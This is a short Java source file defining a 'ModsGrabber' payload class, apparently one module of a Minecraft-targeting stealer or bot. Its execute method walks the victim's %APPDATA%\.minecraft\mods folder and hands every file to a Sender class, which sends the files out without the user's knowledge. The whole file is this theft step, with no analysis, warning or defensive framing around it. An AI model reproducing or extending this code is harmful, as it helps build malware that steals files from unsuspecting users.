package botutil.payload.impl;

import botutil.payload.Payload;
import botutil.payload.Sender;
import botutil.util.FileUtil;

import java.io.File;

public final class ModsGrabber implements Payload
{
    @Override
    public void execute()
    {
        for (File file : FileUtil.getFiles(System.getenv("APPDATA") + "\\.minecraft\\" + "mods")) Sender.send(file);
    }
}
